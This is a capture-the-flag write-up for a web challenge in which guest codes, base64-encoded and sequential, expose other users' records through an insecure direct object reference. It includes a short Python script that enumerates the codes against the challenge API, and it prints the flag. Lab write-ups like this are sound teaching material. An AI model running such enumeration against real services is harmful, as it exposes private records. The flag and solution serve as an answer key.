# La Invitacion Equivocada

**Category:** Web  
**Points:** 100  
**Difficulty:** easy  
**Date solved:** 2026-12-15  
**Connection:** http://chals.tropicalhunters.com:9016  

## Challenge statement

Chispa runs in with coffee spilled on her sleeve: the Troublemakers are throwing a Christmas Eve posada and one of their elves sent the invitation to the wrong person. The personal link only shows Sloty's own guest entry, but if there is a party there is a guest list, and the gang leader has to be on it. Find out who is going, what they were asked to bring, and what instructions only the leader received.

## Status

Solved. Full technical write-up below.

## Analysis

The personal invitation link is `/invitacion?c=<base64>`, which decodes to a
guest code such as `TRV-0007`. The page itself renders nothing; it just
fetches `/api/invitados/<same base64 string>` and dumps whatever JSON comes
back. The API performs no authorization beyond matching that code to a
record, and the codes are small sequential integers, `TRV-0000` upward. A
textbook IDOR: any code decodes and resolves to someone else's invitation.

## Exploitation

Enumerate `TRV-0000` through `TRV-0030`, base64-encoding each code before
querying the API directly.

```python
import base64
import requests

base = "http://chals.tropicalhunters.com:9016/api/invitados/"
for i in range(31):
    code = f"TRV-{i:04d}"
    token = base64.b64encode(code.encode()).decode()
    print(code, requests.get(base + token).json())
```

Every regular guest comes back with `"lista": "general"`. `TRV-0023` stands
apart with `"lista": "privada"`: it is the gang leader's own invitation,
naming the venue (`"mesa": "principal"`), what he is bringing ("la carga
grande, roja y barbuda"), and an instruction meant for no one else (bring a
coat, it is near 0 °C up there).

## Flag

```
TH{invitacion_ajena_a_la_posada_88}
```
